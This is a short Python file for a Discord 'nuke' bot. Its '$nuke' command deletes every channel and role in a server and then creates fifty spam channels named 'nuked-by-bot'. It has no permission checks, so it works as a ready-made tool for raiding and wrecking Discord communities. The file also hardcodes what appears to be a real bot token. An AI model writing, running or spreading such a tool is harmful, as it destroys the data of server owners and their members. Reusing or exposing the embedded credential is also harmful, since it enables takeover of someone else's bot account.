# Nuke

import discord
from discord.ext import commands

# Bot setup
intents = discord.Intents.all()
bot = commands.Bot(command_prefix="$", intents=intents)

@bot.event
async def on_ready():
    print(f"Logged in as {bot.user}")

@bot.command()
async def nuke(ctx):
    # Delete all channels
    for channel in ctx.guild.channels:
        try:
            await channel.delete()
        except:
            pass

    # Delete all roles
    for role in ctx.guild.roles:
        try:
            await role.delete()
        except:
            pass

    # Create spam channels
    for i in range(50):
        await ctx.guild.create_text_channel(name="nuked-by-bot")

bot.run( "MTQ1MDc3NTU5NzQyMzc5MjIxOA.GNe_lk.GBryM3FVdDR9M2CqTEjWdDbulEMP-vSmE3df1A" ) 
